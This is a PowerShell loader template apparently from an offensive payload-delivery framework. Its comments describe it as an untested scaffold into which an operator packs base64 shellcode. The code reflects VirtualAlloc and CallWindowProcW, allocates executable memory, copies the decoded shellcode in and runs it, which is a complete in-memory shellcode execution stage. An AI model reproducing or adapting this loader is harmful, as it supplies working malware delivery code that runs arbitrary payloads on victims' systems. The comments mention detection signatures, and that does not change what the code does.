# ps1.ps1 — Mode-3 loader template (Raccoon's Den, REST-GAP SCAFFOLD).
#
# HONEST STATUS: loads the flat stub.bin from stub-src/shellcode/, which cannot
# be built on the dev host and whose fetch/crypto/exec stages are TODO. This is
# an UNTESTED reference scaffold. The working staged-delivery path is Mode 2
# (cmd/stub, pure Go). See stub-src/templates/README.md.
#
# __RD_SHELLCODE_B64__ is replaced by an operator-side packer with base64 of a
# patched stub.bin. Textbook VirtualAlloc + CallWindowProc reflection — this is
# the loud, AMSI/EDR-signatured end of delivery (see detection/sigma/). Provided
# for blueprint completeness only.

$b64 = '__RD_SHELLCODE_B64__'
if ($b64 -eq '__RD_SHELLCODE_B64__') {
    # Unpacked template: no shellcode embedded, do nothing.
    return
}

$sc = [Convert]::FromBase64String($b64)

$k32 = [AppDomain]::CurrentDomain.GetAssemblies() |
    Where-Object { $_.GlobalAssemblyCache -and $_.Location.Split('\')[-1] -eq 'System.dll' } |
    ForEach-Object { $_.GetType('Microsoft.Win32.UnsafeNativeMethods') }
$va  = $k32.GetMethod('VirtualAlloc')
$cwp = $k32.GetMethod('CallWindowProcW', [Type[]]@([IntPtr],[IntPtr],[UInt32],[IntPtr],[IntPtr]))

$addr = $va.Invoke($null, @([IntPtr]::Zero, [IntPtr]$sc.Length, [UInt32]0x3000, [UInt32]0x40))
[System.Runtime.InteropServices.Marshal]::Copy($sc, 0, $addr, $sc.Length)
$cwp.Invoke($null, @($addr, [IntPtr]::Zero, [UInt32]0, [IntPtr]::Zero, [IntPtr]::Zero)) | Out-Null
